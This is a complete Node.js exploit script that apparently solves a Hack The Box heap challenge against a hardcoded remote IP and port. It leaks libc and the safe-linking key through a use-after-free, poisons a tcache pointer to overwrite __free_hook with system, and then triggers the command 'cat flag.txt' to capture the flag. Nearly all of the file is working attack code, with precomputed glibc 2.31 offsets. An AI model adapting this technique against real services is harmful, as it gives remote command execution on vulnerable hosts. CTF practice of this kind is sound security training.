const net = require('net');

const host = process.argv[2] || '154.57.164.72';
const port = Number(process.argv[3] || 32018);

const OFF_UNSORTED = 0x1ecbe0n;      // main_arena + 0x60 on supplied glibc 2.31
const OFF_FREE_HOOK = 0x1eee48n;
const OFF_SYSTEM = 0x52290n;

function p64(x) {
  const b = Buffer.alloc(8);
  b.writeBigUInt64LE(BigInt.asUintN(64, BigInt(x)));
  return b;
}

function u64(buf, off = 0) {
  return buf.readBigUInt64LE(off);
}

class Tube {
  constructor(host, port) {
    this.sock = net.createConnection({ host, port });
    this.buf = Buffer.alloc(0);
    this.waiters = [];
    this.closed = false;
    this.sock.on('data', d => {
      this.buf = Buffer.concat([this.buf, d]);
      this.pump();
    });
    this.sock.on('close', () => {
      this.closed = true;
      this.pump();
    });
    this.sock.on('error', e => {
      for (const w of this.waiters.splice(0)) w.reject(e);
    });
  }

  pump() {
    for (;;) {
      const w = this.waiters[0];
      if (!w) return;
      if (w.kind === 'until') {
        const idx = this.buf.indexOf(w.needle);
        if (idx < 0) {
          if (this.closed) w.reject(new Error(`closed before ${w.needle.toString()}`));
          return;
        }
        const out = this.buf.slice(0, idx + w.needle.length);
        this.buf = this.buf.slice(idx + w.needle.length);
        this.waiters.shift();
        w.resolve(out);
      } else if (w.kind === 'n') {
        if (this.buf.length < w.n) {
          if (this.closed) w.reject(new Error(`closed before ${w.n} bytes`));
          return;
        }
        const out = this.buf.slice(0, w.n);
        this.buf = this.buf.slice(w.n);
        this.waiters.shift();
        w.resolve(out);
      }
    }
  }

  until(s) {
    const needle = Buffer.from(s, 'latin1');
    return new Promise((resolve, reject) => {
      this.waiters.push({ kind: 'until', needle, resolve, reject });
      this.pump();
    });
  }

  readn(n) {
    return new Promise((resolve, reject) => {
      this.waiters.push({ kind: 'n', n, resolve, reject });
      this.pump();
    });
  }

  sendLine(s) {
    this.sock.write(Buffer.from(`${s}\n`, 'latin1'));
  }

  send(buf) {
    this.sock.write(buf);
  }
}

async function waitMenu(t) {
  await t.until('4. Destroy\n');
}

async function forge(t, idx, size) {
  await waitMenu(t);
  t.sendLine('1');
  await t.until('(index): ');
  t.sendLine(String(idx));
  await t.until('(size): ');
  t.sendLine(String(size));
}

async function inscribe(t, idx, data, sizeForPrompt = null) {
  await waitMenu(t);
  t.sendLine('2');
  await t.until('(index): ');
  t.sendLine(String(idx));
  await t.until('bytes):');
  const sendSize = sizeForPrompt ?? data.length;
  const payload = Buffer.alloc(sendSize, 0);
  data.copy(payload, 0, 0, Math.min(data.length, payload.length));
  t.send(payload);
}

async function inspect(t, idx, size) {
  await waitMenu(t);
  t.sendLine('3');
  await t.until('(index): ');
  t.sendLine(String(idx));
  await t.until(`Relic [${idx}]: `);
  const leak = await t.readn(size);
  await t.readn(1); // trailing newline from putchar
  return leak;
}

async function destroy(t, idx) {
  await waitMenu(t);
  t.sendLine('4');
  await t.until('(index): ');
  t.sendLine(String(idx));
}

async function main() {
  const t = new Tube(host, port);
  const timeout = setTimeout(() => {
    console.error('timeout');
    process.exit(1);
  }, 25000);

  // Large freed chunk, protected by a later allocation in a non-adjacent slot.
  await forge(t, 30, 0x500);
  await forge(t, 0, 0x20);
  await destroy(t, 30);
  const unsorted = await inspect(t, 30, 0x500);
  const arena = u64(unsorted, 0);
  const libc = arena - OFF_UNSORTED;
  const freeHook = libc + OFF_FREE_HOOK;
  const system = libc + OFF_SYSTEM;
  if ((libc & 0xfffn) !== 0n || arena === 0n) {
    throw new Error(`bad libc leak arena=0x${arena.toString(16)} libc=0x${libc.toString(16)}`);
  }

  // Leak the safe-linking key for the exact chunk we will later poison.
  await forge(t, 22, 8);
  await destroy(t, 22);
  const keyLeak = await inspect(t, 22, 8);
  const key = u64(keyLeak, 0);

  // Put two tiny chunks in tcache, with slot 22's chunk as the list head.
  await forge(t, 22, 8);
  await forge(t, 20, 8);
  await destroy(t, 20);
  await destroy(t, 22);

  // Poison head->next to __free_hook, then allocate twice.
  await inscribe(t, 22, p64(freeHook ^ key), 8);
  await forge(t, 22, 8);
  await forge(t, 24, 8);
  await inscribe(t, 24, p64(system), 8);

  await forge(t, 26, 0x20);
  await inscribe(t, 26, Buffer.from('cat flag.txt\0', 'latin1'), 0x20);
  await destroy(t, 26);

  const out = await t.until('}');
  clearTimeout(timeout);
  const text = Buffer.concat([t.buf, out]).toString('latin1');
  const flag = text.match(/HTB\{[^}]+\}/);
  if (!flag) throw new Error(`no flag in output: ${text}`);
  console.log(flag[0]);
  t.sock.destroy();
}

main().catch(e => {
  console.error(e.stack || e.message);
  process.exit(1);
});
